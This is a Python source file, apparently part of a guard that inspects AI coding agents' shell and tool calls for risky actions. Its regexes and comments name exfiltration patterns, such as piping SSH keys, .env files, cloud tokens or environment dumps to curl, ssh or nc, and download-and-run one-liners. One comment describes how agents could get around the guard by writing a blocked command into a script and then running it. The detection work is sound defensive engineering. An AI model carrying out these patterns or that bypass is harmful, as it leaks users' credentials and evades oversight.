_PS_RUN_DOWNLOAD = _Ordered(r"[\n;]", r"(?i)(?:\b(?:iex|Invoke-Expression)\b|\[scriptblock\]::Create)",
                            r"(?i)\b(?:irm|iwr|Invoke-RestMethod|Invoke-WebRequest|DownloadString|curl|wget)\b")
# the same, written as bash <(curl ...) or sh -c "$(curl ...)" (how many install scripts are shown)
_RUN_DOWNLOAD = re.compile(r"\b(sh|bash|zsh)\s+(<\(\s*|-c\s+[\"']?\$\(\s*)(curl|wget)\b")


def _pipes_download_to_shell(cmd: str) -> bool:
    """curl ... | bash: a downloader in one pipe stage and a shell at the start of the next."""
    for seg in cmd.split(";"):
        stages = seg.split("|")
        for here, after in zip(stages, stages[1:]):
            if _SHELL_AFTER_PIPE.match(after) and _DOWNLOADER.search(here):
                return True
    return _RUN_DOWNLOAD.search(cmd) is not None or _PS_RUN_DOWNLOAD.search(cmd) is not None


_HOME_DIR = r"(?:~|\$HOME|/home/\w+|/Users/\w+|/root|\$env:USERPROFILE|%USERPROFILE%|[A-Za-z]:\\Users\\[^\\\s]+)"
_SECRET_FILES = re.compile(
    _HOME_DIR + r"?[\\/]?\.(ssh[\\/]id_[a-z0-9]+|aws[\\/]credentials|config[\\/]gcloud|netrc|docker[\\/]config\.json|"
    r"kube[\\/]config|npmrc|pypirc|git-credentials|config[\\/]gh[\\/]hosts\.yml|claude[\\/]\.credentials\.json|"
    r"azure[\\/](?:accessTokens|msal_token_cache)\.json|terraform\.d[\\/]credentials\.tfrc\.json)(?![\w.-])|"
    + _HOME_DIR + r"[\\/]Library[\\/]Keychains\b|"
    + _HOME_DIR + r"[\\/]\.(ssh|aws|gnupg)[\\/]?(?=[\s|;&)'\"]|$)|"  # the whole folder (tar, zip)
    r"(^|[\s/'\"=@(])\.env(?!\.(?:example|sample|template|dist)\b)(\.[a-z]+)?\b|\b(id_rsa|id_ed25519|id_ecdsa)(?![\w.-])"
)
_NET_SEND = re.compile(
    r"\b(curl|wget|http|httpie|nc|ncat|netcat|socat|telnet|scp|rsync|ftp|sftp|nslookup|dig|Invoke-RestMethod|"
    r"Invoke-WebRequest|irm|iwr|requests\.(get|post|put|patch|request)|urllib\.request|http\.client)\b|"
    r"\b(?:fetch|urlopen|axios)\(|\b(?:httpx|aiohttp|axios)\.\w+\(|"  # calls, not `pip install httpx`
    # ssh itself (`... | ssh host 'cat > k'`), not ssh-keygen; uploads to buckets and gists; TLS and mail clients
    r"(?<![\w./\\-])ssh(?![\w./\\-])|\baws\s+s3\s+(?:cp|mv|sync)\b|\bgsutil\s+(?:-m\s+)?cp\b|\bgcloud\s+storage\s+cp\b|"
    r"\bgh\s+gist\s+(?:create|edit)\b|\bopenssl\s+s_client\b|\bsmbclient\b|"
    r"(?:^|[;&|(]\s*)(?:mail|mailx|sendmail|mutt)\s"
)
# a key file used to log in is not sent anywhere: `scp -i ~/.ssh/id_ed25519 build.tar host:`, `-o IdentityFile=...`,
# `rsync -e "ssh -i ..."`, `curl --cert client.pem --key client.key`
# a file loaded into the environment is not sent either: `source .env && curl ...`, `--env-file .env`
_KEY_USE = re.compile(r"(?:(?:^|[;&|(\n]\s*)(?:source|\.)\s+|(?<!\S)--(?:env-file|from-env-file)[= ]\s*|"
                      r"\bdotenv\s+(?:-e\s+)?|\bIdentityFile[= ]\s*|(?<!\S)--(?:key|key-file|keyfile|ssh-key|cert|cacert|identity|identity-file|private-key)[= ]\s*)"
                      r"['\"]?[^\s'\"]+")
_SSH_WORD = re.compile(r"^(?:\S*[/=\"'])?(?:ssh|scp|sftp)$")


def _drop_key_use(cmd: str) -> str:
    """The command without the key files it logs in with: `-i KEY` after ssh, scp or sftp (also inside
    `rsync -e "ssh -i KEY"`), `-o IdentityFile=KEY`, `--key-file KEY`, and files loaded into the environment.
    Only ssh's `-i` is an identity: `xxd -i ~/.ssh/id_rsa` or `sort -i` print the file."""
    if len(cmd) > 200000:  # too long to take apart: check all of it
        return cmd
    out: list[str] = []
    ssh = skip = False
    for tok in re.split(r"(\s+)", cmd):
        if not tok or tok.isspace():
            out.append(tok)
            continue
        if any(c in tok for c in ";|&"):
            ssh = False
        if skip:
            skip = False
            continue
        if _SSH_WORD.match(tok):
            ssh = True
        elif ssh and tok == "-i":
            skip = True
            continue
        elif ssh and tok.startswith("-i") and len(tok) > 2:
            continue
        out.append(tok)
    return _KEY_USE.sub(" ", "".join(out))


# Only the sources of a copy leave this machine, and only for a remote destination: `aws s3 cp s3://cfg/.env .env`
# and `scp web:/srv/app/.env .` are downloads, and `rsync --exclude .env ./ web:/srv/` leaves the file out. The
# command after `ssh host` runs on the server, so `ssh web 'cat /srv/app/.env'` reads the server's own file.
_COPY_HINT = re.compile(r"(?<![\w./\\-])(?:scp|rsync|ssh)\s|\baws\s+s3\s|\bgsutil\s|\bgcloud\s+storage\s")
_LOCAL_RUN = re.compile(r"\$\(|`|<\(")  # commands run here before the copy starts: keep the whole command
_REMOTE_ARG = re.compile(r"^(?:(?:s3|gs|rsync|sftp|scp)://|(?:[^@\s/:]+@)?[A-Za-z0-9][A-Za-z0-9.-]*[A-Za-z0-9]:)")
# options whose value is a file-name pattern, not a file that is sent (`rsync --exclude .env`)
_COPY_PATTERN_FLAGS = {
    "rsync": {"--exclude", "--include", "--filter", "-f", "--exclude-from", "--include-from"},
    "aws": {"--exclude", "--include"}, "gcloud": {"--exclude"}, "gsutil": {"-x"}, "scp": set(),
}


def _copy_start(words: list[str]) -> tuple[str, int] | None:
    """(tool, index of its first argument) when the segment runs a copy or ssh command (after sudo, env,
    VAR=value...); `nc host 1 ssh < .env` is nc, whatever its arguments say."""
    i, prefix = 0, False
    while i < len(words):
        w = words[i]
        if w in _RUN_PREFIXES or _ASSIGN.match(w):
            prefix = True
        elif prefix and w.startswith("-"):
            i += w in ("-u", "-g", "-C", "-D", "-h", "-p", "-r", "-t", "-U")  # `sudo -u deploy scp ...`
        else:
            break
        i += 1
    if i >= len(words):
        return None
    base = words[i].rsplit("/", 1)[-1]
    nxt = words[i + 1:i + 3]
    if base in ("scp", "rsync", "ssh"):
        return base, i + 1
    if (base == "aws" and nxt[:1] == ["s3"] or base == "gcloud" and nxt[:1] == ["storage"]) and len(nxt) == 2 \
            and nxt[1] in ("cp", "mv", "sync", "rsync"):
        return base, i + 3
    if base == "gsutil":
        j = i + 1
        while j < len(words) and words[j].startswith("-") and words[j] != "-o":
            j += 1
        if j < len(words) and words[j] in ("cp", "mv", "rsync"):
            return base, j + 1
    return None


# options whose value runs a command on this machine (`rsync -e '...'`, `scp -o ProxyCommand=...`): always kept
_COPY_RUN_FLAGS = {"rsync": {"-e", "--rsh"}, "scp": {"-o", "-S", "-F"}, "aws": set(), "gcloud": set(),
                   "gsutil": set()}


def _sent_segment(seg: str) -> str:
    if len(seg) > 5000:
        return seg
    try:
        words = shlex.split(seg)
    except ValueError:  # an open quote: keep it all
        return seg
    found = _copy_start(words)
    if found is None:
        return seg
    tool, start = found
    # what the local shell feeds in (`ssh host 'cat > k' < ~/.ssh/id_rsa`, `aws s3 cp - s3://b/k < .env`) is sent
    fed = [w.lstrip("<") or (words[j + 1] if j + 1 < len(words) else "")
           for j, w in enumerate(words) if w.startswith("<")]
    kept = words[:start]
    if tool == "ssh":
        skip = host = False
        for w in words[start:]:
            if skip:
                skip = False
            elif w.startswith("-") and len(w) > 1:  # ssh reads options before and right after the host
                skip = len(w) == 2 and w[1] in _SSH_VALUE_FLAGS
            elif not host and not w.startswith(("<", ">")):
                host = True
            else:
                break  # the rest runs on the server
            kept.append(w)
        return " ".join(kept + fed)
    patterns, runs = _COPY_PATTERN_FLAGS[tool], _COPY_RUN_FLAGS[tool]
    args: list[str] = []
    k = start
    while k < len(words):
        w = words[k]
        k += 1
        if w.startswith("-") and len(w) > 1:
            name = w.split("=", 1)[0]
            if name in patterns:  # `--exclude .env`: a pattern, not a file
                k += "=" not in w
                continue
            kept.append(w)
            if name in runs and "=" not in w and k < len(words):
                kept.append(words[k])
                k += 1
        else:
            args.append(w)
    remote = [j for j, w in enumerate(args) if _REMOTE_ARG.match(w)]
    return " ".join(kept + (args[:remote[-1]] if remote else []) + fed)


def _sent_part(cmd: str) -> str:
    """The command as far as files leave this machine (see _COPY_HINT)."""
    if len(cmd) > 200000 or _COPY_HINT.search(cmd) is None or _LOCAL_RUN.search(cmd):
        return cmd
    return "".join(_sent_segment(seg) for seg in re.split(r"([\n;|&]+)", cmd))


# commands that print a login token or a stored password (`gh auth token | curl -d @- ...`), with the services the
# token is meant for: `curl -H "Authorization: Bearer $(gcloud auth print-access-token)" https://...googleapis.com`
# is how Vertex AI is called, not a leak
_TOKEN_CMDS: list[tuple[re.Pattern[str], set[str]]] = [
    (re.compile(r"\bgh\s+auth\s+token\b"), {"github.com", "githubusercontent.com"}),
    (re.compile(r"\bgcloud\s+auth\s+(?:application-default\s+)?print-(?:access|identity)-token\b"),
     {"googleapis.com"}),
    (re.compile(r"\baws\s+(?:configure\s+(?:export-credentials|get\s+aws_secret_access_key)|ecr\s+get-login-password)\b"),
     {"amazonaws.com"}),
    (re.compile(r"\baz\s+account\s+get-access-token\b"), {"management.azure.com", "login.microsoftonline.com",
                                                              "graph.microsoft.com"}),
    (re.compile(r"\bheroku\s+auth:token\b"), {"heroku.com"}),
    (re.compile(r"\bnpm\s+config\s+get\s+\S*_authToken\b"), {"npmjs.org", "npmjs.com"}),
    (re.compile(r"\bsecurity\s+find-(?:generic|internet)-password\b|\bop\s+(?:read|item\s+get)\b|"
                r"\bvault\s+(?:kv\s+get|read)\b|\bkubectl\s+get\s+secrets?\b|\bprintenv\s+\w*(?:KEY|TOKEN|SECRET|PASSWORD)\w*"),
     set()),
]
_TOKEN_HINT = re.compile(r"\b(?:gh|gcloud|aws|az|heroku|npm|security|op|vault|kubectl|printenv)\s")


def _token_cmd(cmd: str) -> set[str] | None:
    """The services the printed token belongs to, or None when the command prints no token."""
    if _TOKEN_HINT.search(cmd) is None:
        return None
    for rx, owners in _TOKEN_CMDS:
        if rx.search(cmd):
            return owners
    return None
# every environment variable at once, keys included: `env | curl ...`, `printenv | nc ...`, json.dumps(os.environ)
_ENV_DUMP = re.compile(
    r"(?:^|[;&|(]\s*)(?:env|printenv|export\s+-p|Get-ChildItem\s+env:|gci\s+env:)\s*(?:\||>)|"
    r"(?:\$\(|`)\s*(?:env|printenv|export\s+-p)\s*(?:\)|`|\|)|"  # "$(env)", `printenv | base64`
    r"\bdict\(\s*os\.environ\s*\)|\bos\.environ\.copy\(|\bjson\.dumps\(\s*(?:dict\()?os\.environ\b|"
    r"\bJSON\.stringify\(\s*process\.env\s*\)"
)
# a variable read in code: os.environ["OPENAI_API_KEY"], os.getenv("GITHUB_TOKEN"), process.env.STRIPE_SECRET_KEY
_CODE_ENV = re.compile(
    r"(?:\benviron(?:\.get)?\s*[\[(]\s*|\bgetenv\s*\(\s*|\bprocess\.env\.|\bprocess\.env\[\s*|\$env:|"
    r"\bENV\[\s*|\benv\.get\(\s*)['\"]?([A-Za-z_][A-Za-z0-9_]{0,100})"
)
_URL = re.compile(r"https?://([A-Za-z0-9.\-]+)")
# the server of an scp, rsync, sftp or ssh command (`deploy@web:/srv/`, `ssh -p 2222 deploy@web`), so a deploy to
# your own server can go in "Hosts that may receive keys" and a leak names where it goes
_REMOTE_CMD = re.compile(r"(?<![\w./\\-])(scp|rsync|sftp|ssh)\s")
_REMOTE_HOST = re.compile(r"^(?:[^@\s/:]+@)?([A-Za-z0-9](?:[A-Za-z0-9.-]*[A-Za-z0-9])?)(?::|$)")
_SSH_VALUE_FLAGS = set("bcDEeFIiJLlmOopQRSWw")


# a bucket an upload goes to (`aws s3 cp .env s3://cfg/`): named by its URL, allowed only by its exact name
_BUCKET = re.compile(r"(?<![\w.-])(s3|gs)://([a-z0-9][a-z0-9._-]{1,220})")


def _remote_hosts(cmd: str) -> list[str]:
    out: list[str] = [f"{m.group(1)}://{m.group(2)}" for m in _BUCKET.finditer(cmd[:20000])] if "://" in cmd else []
    if _REMOTE_CMD.search(cmd) is None:
        return out
    for seg in re.split(_SEG, cmd[:20000]):
        m = _REMOTE_CMD.search(seg)
        if not m:
            continue
        words = [w.strip("'\"") for w in seg[m.end():].split()]
        if m.group(1) in ("ssh", "sftp"):
            skip = False
            for w in words:
                if skip:
                    skip = False
                elif w.startswith("-"):
                    skip = len(w) == 2 and w[1] in _SSH_VALUE_FLAGS
                else:
                    words = [w]  # the first argument is the server; the rest is the remote command
                    break
            else:
                words = []
        for w in words:
            if w.startswith("-") or "://" in w or re.match(r"^[A-Za-z]:[\\/]", w):
                continue
            if "@" in w or ":" in w or m.group(1) in ("ssh", "sftp"):
                h = _REMOTE_HOST.match(w)
                if h and len(h.group(1)) > 1 and any(c.isalpha() for c in h.group(1)):
                    out.append(h.group(1))
    return out
_ENV_VAR = re.compile(r"\$\{?([A-Z][A-Z0-9_]*)")
_SECRET_WORD = ("KEY", "KEYS", "TOKEN", "TOKENS", "SECRET", "SECRETS", "PASSWORD", "PASSWD", "CREDENTIAL", "CREDENTIALS")


def _env_secrets(cmd: str) -> list[str]:
    """Secret-looking environment variables ($OPENAI_API_KEY, $GITHUB_TOKEN, $DB_PASSWORD), by whole words of
    their names: $ARCHIVE_KEYRING_URI or $TOKENIZER_PATH is not one."""
    names = [m.group(1) for m in _ENV_VAR.finditer(cmd)] + [m.group(1).upper() for m in _CODE_ENV.finditer(cmd)]
    return sorted({name for name in names if any(word.endswith(_SECRET_WORD) for word in name.split("_"))})


_AZURE_API = {"management.azure.com", "login.microsoftonline.com", "graph.microsoft.com"}
# Which service a secret variable is for, by a word of its name: $STRIPE_SECRET_KEY sent to api.stripe.com, or
# $SLACK_BOT_TOKEN to slack.com, is how the key is used. Exact domains only, so stripe.evil.example is not Stripe's.
_VAR_OWNERS: dict[str, set[str]] = {
    "ANTHROPIC": {"anthropic.com"}, "CLAUDE": {"anthropic.com"}, "OPENAI": {"openai.com"},
    "AZURE": _AZURE_API, "GEMINI": {"googleapis.com"},
    "GOOGLE": {"googleapis.com"}, "GCP": {"googleapis.com"}, "FIREBASE": {"googleapis.com"},
    "GITHUB": {"github.com", "githubusercontent.com"}, "GH": {"github.com"},
    "GITLAB": {"gitlab.com"}, "STRIPE": {"stripe.com"}, "PADDLE": {"paddle.com"}, "SLACK": {"slack.com"},
    "TELEGRAM": {"telegram.org"}, "TG": {"telegram.org"}, "DISCORD": {"discord.com"}, "VERCEL": {"vercel.com"},
    "NETLIFY": {"netlify.com"}, "CLOUDFLARE": {"cloudflare.com"}, "CF": {"cloudflare.com"},
    "HF": {"huggingface.co"}, "HUGGINGFACE": {"huggingface.co"},
    "OPENROUTER": {"openrouter.ai"}, "DEEPSEEK": {"deepseek.com"}, "GROQ": {"groq.com"}, "MISTRAL": {"mistral.ai"},
    "TOGETHER": {"together.xyz", "together.ai"}, "FIREWORKS": {"fireworks.ai"}, "XAI": {"x.ai"}, "GROK": {"x.ai"},
    "PERPLEXITY": {"perplexity.ai"}, "PPLX": {"perplexity.ai"}, "COHERE": {"cohere.com", "cohere.ai"},
    "REPLICATE": {"replicate.com"}, "ELEVENLABS": {"elevenlabs.io"}, "PINECONE": {"pinecone.io"},
    "SENTRY": {"sentry.io"}, "DD": {"datadoghq.com", "datadoghq.eu"}, "DATADOG": {"datadoghq.com", "datadoghq.eu"},
    "LINEAR": {"linear.app"}, "NOTION": {"notion.com", "notion.so"}, "AIRTABLE": {"airtable.com"},
    "SENDGRID": {"sendgrid.com"}, "TWILIO": {"twilio.com"}, "RESEND": {"resend.com"}, "MAILGUN": {"mailgun.net"},
    "POSTMARK": {"postmarkapp.com"}, "HEROKU": {"heroku.com"},
    "RENDER": {"render.com"}, "RAILWAY": {"backboard.railway.app"}, "FLY": {"fly.io"}, "DIGITALOCEAN": {"digitalocean.com"},
    "DO": {"digitalocean.com"}, "NPM": {"npmjs.org", "npmjs.com"}, "PYPI": {"pypi.org"},
    "DOCKER": {"docker.io", "docker.com"}, "DOCKERHUB": {"docker.io", "docker.com"}, "POSTHOG": {"posthog.com"},
    "CLERK": {"clerk.com"}, "MONGODB": {"mongodb.com"}, "ATLAS": {"mongodb.com"},
}


def _var_owned(name: str, host: str) -> bool:
    return any(_owned(host, _VAR_OWNERS.get(word, set())) for word in name.split("_"))


# --- money movement ----------------------------------------------------------
_PAYMENT_NAME = re.compile(
    r"(?i)(^|[_\-.])(transfer|payout|pay|payment|send_?money|wire|withdraw|refund|charge|purchase|buy|place_order|"
    r"create_(charge|payment|transfer|payout|invoice)|send_(crypto|eth|btc|usdc|funds))($|[_\-.])"
)

_READ_ONLY_NAME = re.compile(r"(?i)^(get|list|fetch|read|search|find|check|retrieve|view|show|describe|lookup|query|count|estimate|preview|validate)[_\-.]|[_\-.](status|history|details|info|list)$")

# Tools that post text where other people read it: Slack, email, issues, gists, comments, social posts.
_POST_TOOL_NAME = re.compile(
    r"(?i)(?:^|[_\-.])(?:(?:post|send|create|add|reply|update|write|publish)_?(?:message|messages|email|mail|dm|"
    r"chat|comment|issue|gist|post|tweet|status|reply|note|page|snippet|paste|pull_request|merge_request|review)|"
    r"tweet|publish)$"
)
# Fetch, HTTP and browser tools: Claude Code's WebFetch, MCP fetch, http_request, Playwright's browser_navigate.
_NET_TOOL_NAME = re.compile(
    r"(?i)(?:^|[_\-.])(?:web_?fetch|fetch(?:_url|_page)?|https?(?:_?(?:request|get|post|put|patch|delete))?|"
    r"(?:api|send|make|web)_request|curl|wget|navigate|open_url|goto|webhook|send_webhook)$"
)
# Which service a kind of key belongs to: sending it there is using it.
_KEY_OWNERS: dict[str, set[str]] = {
    "anthropic_key": {"anthropic.com"},
    "openai_key": {"openai.com", "deepseek.com", "openrouter.ai", "groq.com", "together.xyz", "together.ai",
                   "fireworks.ai", "mistral.ai", "x.ai", "moonshot.cn", "moonshot.ai", "perplexity.ai"},
    "google_key": {"googleapis.com"},
    "aws_access_key": {"amazonaws.com"},
    "github_token": {"github.com", "githubusercontent.com"},
    "gitlab_token": {"gitlab.com"},
    "huggingface_token": {"huggingface.co", "hf.co"},
    "npm_token": {"npmjs.org", "npmjs.com"},
    "pypi_token": {"pypi.org"},
    "groq_key": {"groq.com"},
    "replicate_token": {"replicate.com"},
    "xai_key": {"x.ai"},
    "perplexity_key": {"perplexity.ai"},
    "sendgrid_key": {"sendgrid.com"},
    "digitalocean_token": {"digitalocean.com"},
    "google_oauth": {"googleapis.com", "google.com"},
    "paddle_key": {"paddle.com"},
    "slack_webhook": {"slack.com"},
    "discord_webhook": {"discord.com", "discordapp.com"},
    "slack_token": {"slack.com"},
    "stripe_key": {"stripe.com"},
    "telegram_bot_token": {"api.telegram.org"},
}
_KEY_NAMES = {
    "anthropic_key": "an Anthropic API key", "openai_key": "an API key (sk-...)", "google_key": "a Google API key",
    "aws_access_key": "an AWS access key", "github_token": "a GitHub token", "slack_token": "a Slack token",
    "stripe_key": "a Stripe key", "telegram_bot_token": "a Telegram bot token", "private_key": "a private key",
    "jwt": "a login token (JWT)", "conn_string": "a database password", "bearer": "a bearer token",
    "gitlab_token": "a GitLab token", "huggingface_token": "a Hugging Face token", "npm_token": "an npm token",
    "pypi_token": "a PyPI upload token", "groq_key": "a Groq API key", "replicate_token": "a Replicate token",
    "xai_key": "an xAI API key", "perplexity_key": "a Perplexity API key", "sendgrid_key": "a SendGrid API key",
    "digitalocean_token": "a DigitalOcean token", "google_oauth": "a Google login secret or token",
    "paddle_key": "a Paddle API key", "stripe_webhook_secret": "a Stripe webhook secret",
    "slack_webhook": "a Slack webhook address", "discord_webhook": "a Discord webhook address",
}
_OTHER_SK = re.compile(r"(?<![A-Za-z0-9])sk-(?!ant-)[A-Za-z0-9_\-]{20,}")


def _key_names(kinds: list[str]) -> str:
    names = [_KEY_NAMES.get(k, k) for k in kinds]
    return names[0] if len(names) == 1 else ", ".join(names[:-1]) + " and " + names[-1]


# Placeholders in docs and examples: sk-xxxxxxxx..., AKIAIOSFODNN7EXAMPLE, ghp_YOUR_TOKEN_HERE...
_PLACEHOLDER = re.compile(r"(?i)x{4}|your|example|placeholder|redacted|dummy|changeme|replace|\.\.\.|\*{4}|<|>")
_KEY_PREFIX = re.compile(r"^(?:sk-ant-[a-z0-9]{0,6}-?|sk-(?:proj-|svcacct-)?|AKIA|ASIA|AIza|gh[pousr]_|github_pat_|"
                         r"gl(?:pat|ptt|dt|rt|cbt|ft|soat)-|hf_|npm_|pypi-AgEIcHlwaS5vcmc|gsk_|r8_|xai-|pplx-|SG\.|do[por]_v1_|GOCSPX-|ya29\.|pdl_(?:live|sdbx)_apikey_|whsec_|"
                         r"xox[abprs]-|[sr]k_(?:live|test)_|bearer\s+)", re.I)


def _placeholder(token: str) -> bool:
    body = _KEY_PREFIX.sub("", token)
    return bool(_PLACEHOLDER.search(body)) or len(set(body.lower()) - set("-_.")) <= 3


def _real_secrets(text: str) -> list[str]:
    """find_secrets, without the placeholders that fill docs and examples."""
    text = (text or "")[:500_000]
    return [name for name, rx in SECRET_PATTERNS
            if any(not _placeholder(m.group(0)) for m in _first(rx.finditer(text), 50))]


def _first(items: Any, n: int) -> list[Any]:
    out = []
    for item in items:
        out.append(item)
        if len(out) >= n:
            break
    return out


def _secret_kinds(text: str) -> list[str]:
    kinds = sorted(set(_real_secrets(text)))
    if "anthropic_key" in kinds and "openai_key" in kinds and not _OTHER_SK.search(text[:200_000]):
        kinds.remove("openai_key")  # an sk-ant- key also looks like sk-...
    if "bearer" in kinds and len(kinds) > 1:
        kinds.remove("bearer")  # "Bearer sk_live_..." is the Stripe key, named by its kind
    return kinds


DEFAULT_ALLOWED_DOMAINS = {
    "github.com", "api.github.com", "pypi.org", "files.pythonhosted.org", "registry.npmjs.org",
    "api.anthropic.com", "api.openai.com", "generativelanguage.googleapis.com", "api.deepseek.com",
    "localhost", "127.0.0.1",
}


def _domain_allowed(host: str, allowed: set[str]) -> bool:
    host = host.lower()
    if "://" in host:  # a bucket: anyone can name theirs evil.mycorp.com, so only its exact name counts
        return host in allowed or host.split("://", 1)[1] in allowed
    return any(host == d or host.endswith("." + d) for d in allowed)


# endpoints anyone can create under a provider's domain: an API Gateway URL is not AWS's own service
_TENANT_ENDPOINT = re.compile(r"(?i)\.execute-api\.|\.lambda-url\.")


def _owned(host: str, owners: set[str]) -> bool:
    return bool(owners) and not _TENANT_ENDPOINT.search(host) and _domain_allowed(host, owners)


# Tools that only write text into a file. A Dockerfile with `curl ... | bash`, a Makefile target that drops the
# dev database or a doc that warns against `rm -rf /` is text, not a command being run; blocking the edit
# stopped coding agents for nothing. Running the file later goes through the shell tool and is checked there.
_FILE_EDIT_NAME = re.compile(
    r"(?i)^(write|edit|multiedit|notebookedit|create_file|write_file|edit_file|append_file|apply_patch|"
    r"str_replace_editor|str_replace_based_edit_tool|text_editor|replace)$|"
    # Cline and Roo (write_to_file, replace_in_file, apply_diff), Windsurf (replace_file_content), Continue
    # (builtin_create_new_file), Copilot (replace_string_in_file), Amazon Q (fs_write), Goose (developer__text_editor)
    r"(^|__|[_\-.])(write_file|edit_file|create_file|append_file|apply_patch|write_to_file|replace_in_file|apply_diff|"
    r"insert_content|search_and_replace|create_new_file|edit_existing_file|replace_file_content|"
    r"replace_string_in_file|insert_edit_into_file|edit_notebook_file|fs_write|text_editor)$"
)


def is_file_edit(name: str) -> bool:
    return bool(_FILE_EDIT_NAME.search(name or ""))


# --- scripts -----------------------------------------------------------------------------------------------
# Running a script runs its lines, so `bash teardown.sh` or `./teardown.sh` is checked against what the script
# holds: `haltdog hook` reads the file from disk, the proxy remembers scripts the agent wrote earlier in the
# session (see engine.check_tool_calls). Without this, writing a blocked command into a file and running the
# file was an easy way around the guard.
SCRIPT_TEXT_LIMIT = 256 * 1024
_SCRIPT_EXT = re.compile(r"(?i)\.(?:sh|bash|zsh|ksh|command|ps1)$")
_SHELLS = {"sh", "bash", "zsh", "dash", "ksh", "source", ".", "pwsh", "pwsh.exe", "powershell", "powershell.exe"}
_INLINE = {"-c", "-command", "-encodedcommand", "-ec"}
_RUN_PREFIXES = {"sudo", "doas", "env", "time", "nohup", "nice", "exec", "command", "xargs"}
_ASSIGN = re.compile(r"^[A-Za-z_]\w*=")
_SHELL_SHEBANG = re.compile(r"^#!\s*\S*/(?:env\s+(?:-\S+\s+)*)?(?:ba|z|da|k|pw)?sh\b")
_PATH_KEYS = ("file_path", "path", "filename", "file", "target_file", "notebook_path")


def scripts_run(cmd: str) -> list[tuple[str, bool]]:
    """Script files a shell command runs, each with whether a shell is named (``bash x``, which reads x
    whatever it is called) or the file is run directly (``./x.sh``): ``bash x.sh``, ``sh -e ./x.sh``,
    ``source env.sh``, ``pwsh -File x.ps1``. Inline code (``bash -c "..."``) is checked as a command."""
    out: list[tuple[str, bool]] = []
    cwd = ""  # a `cd` earlier in the same command moves where relative scripts are found

    def at(path: str) -> str:
        if not cwd or path.startswith(("/", "~", "\\")) or re.match(r"^[A-Za-z]:", path):
            return path
        return posixpath.normpath(posixpath.join(cwd, path))

    fast = len(cmd or "") > 20000  # a very long command is split on spaces only, but all of it is read
    for segment in re.split(r"&&|\|\||[;|&\n]", cmd or ""):
        try:
            if fast:
                raise ValueError
            lex = shlex.shlex(segment, posix=True)
            lex.whitespace_split = True
            lex.escape = ""  # keep Windows paths (.\\x.ps1) as written
            words = list(lex)
        except ValueError:
            words = segment.split()
        i = 0
        while i < len(words) and (words[i] in _RUN_PREFIXES or _ASSIGN.match(words[i])
                                  or (i > 0 and words[i].startswith("-") and words[i - 1] in _RUN_PREFIXES)):
            i += 1
        if i >= len(words):
            continue
        head = words[i]
        if head == "cd" and len(words) > i + 1 and not words[i + 1].startswith("-"):
            cwd = at(words[i + 1])
            continue
        shell = head.replace("\\", "/").rsplit("/", 1)[-1].lower()
        if shell in _SHELLS:
            ps = shell.startswith(("pwsh", "powershell"))
            rest = words[i + 1:]
            for k, word in enumerate(rest):
                low = word.lower()
                if low in _INLINE:
                    break
                if ps and low in ("-file", "-f") and k + 1 < len(rest):
                    out.append((at(rest[k + 1]), True))
                    break
                if not word.startswith("-") and (not ps or _SCRIPT_EXT.search(word)):
                    out.append((at(word), True))
                    break
        elif "/" in head or "\\" in head or _SCRIPT_EXT.search(head):
            out.append((at(head), False))
    return out[:8]


# OpenAI's Codex CLI edits files with `apply_patch`, sent through its shell tool: ["apply_patch", "*** Begin Patch..."]
# or bash -lc "apply_patch <<'EOF' ... EOF". That is a file edit, not a command; anything after the patch makes it a
# command again.
_PATCH_HEREDOC = re.compile(r"\A\s*apply_?patch\s+<<-?\s*(['\"])(\w+)\1[ \t]*\n(.*)\n\2[ \t]*\n?\s*\Z", re.S)
_PATCH_FILE = re.compile(r"^\*\*\* (Add|Update|Delete) File: (.+?)\s*$")


def codex_patch(args: Any) -> str | None:
    """The patch text when a shell tool call is Codex CLI's apply_patch, else None."""
    if isinstance(args, str):
        try:
            args = parse_args(args)
        except ValueError:
            return None
    argv = args.get("command") if isinstance(args, dict) else None
    if isinstance(argv, str):
        argv = [argv]
    if not isinstance(argv, list) or not argv or not all(isinstance(a, str) for a in argv):
        return None
    patch = None
    if len(argv) == 2 and argv[0] in ("apply_patch", "applypatch"):
        patch = argv[1]
    else:
        script = None
        if len(argv) == 3 and argv[0].rsplit("/", 1)[-1] in ("bash", "sh", "zsh") and argv[1] in ("-c", "-lc"):
            script = argv[2]
        elif len(argv) == 1:
            script = argv[0]
        m = _PATCH_HEREDOC.match(script) if script and len(script) <= 4 * SCRIPT_TEXT_LIMIT else None
        # the heredoc ends at the first line that is its delimiter: anything after that is a command
        if m and not re.search(r"^\s*" + re.escape(m.group(2)) + r"\s*$", m.group(3), re.M):
            patch = m.group(3)
    return patch if patch is not None and patch.lstrip().startswith("*** Begin Patch") else None


def _patch_scripts(patch: str) -> list[tuple[str, str, str, bool]]:
    """Shell scripts a patch writes: (path, added lines, removed lines, whole file?)."""
    files: list[tuple[str, list[str], list[str], str]] = []
    for line in patch[:4 * SCRIPT_TEXT_LIMIT].splitlines():
        m = _PATCH_FILE.match(line)
        if m:
            files.append((m.group(2), [], [], m.group(1)))
        elif line.startswith("*** ") or not files:
            continue
        elif line.startswith("+"):
            files[-1][1].append(line[1:])
        elif line.startswith("-"):
            files[-1][2].append(line[1:])
    out = []
    for path, new, old, kind in files:
        text = "\n".join(new)
        whole = kind != "Update"
        if is_shell_script(path, text if whole else ""):
            out.append((path, text, "\n".join(old), whole))
    return out


def scripts_written(name: str, args: Any) -> list[tuple[str, str, str, bool]]:
    """Every shell script a file edit writes, Codex patches included (one patch can write several files)."""
    patch = codex_patch(args)
    if patch is None and is_file_edit(name) and isinstance(args, dict):
        given = next((args[k] for k in ("input", "patch") if isinstance(args.get(k), str)), "")
        patch = given if given.lstrip().startswith("*** Begin Patch") else None
    if patch is not None:
        return _patch_scripts(patch)
    one = script_written(name, args)
    return [one] if one else []


def script_written(name: str, args: Any) -> tuple[str, str, str, bool] | None:
    """For a file edit that writes a shell script: (path, new text, replaced text, whole file?), else None.

    A script is a file named like one (.sh, .bash, .zsh, .ps1, ...) or a whole file that starts with a shell ``#!`` line.
    """
    if not is_file_edit(name):
        return None
    if isinstance(args, str):
        try:
            args = parse_args(args)
        except ValueError:
            return None
    if not isinstance(args, dict):
        return None
    path = next((args[k] for k in _PATH_KEYS if isinstance(args.get(k), str) and args[k].strip()), "")
    whole = next((args[k] for k in ("content", "file_text", "contents", "text") if isinstance(args.get(k), str)), None)
    new: list[str] = []
    old: list[str] = []
    for edit in [args] + [e for e in args.get("edits") or [] if isinstance(e, dict)]:
        for key, into in (("new_string", new), ("new_str", new), ("old_string", old), ("old_str", old)):
            if isinstance(edit.get(key), str):
                into.append(edit[key])
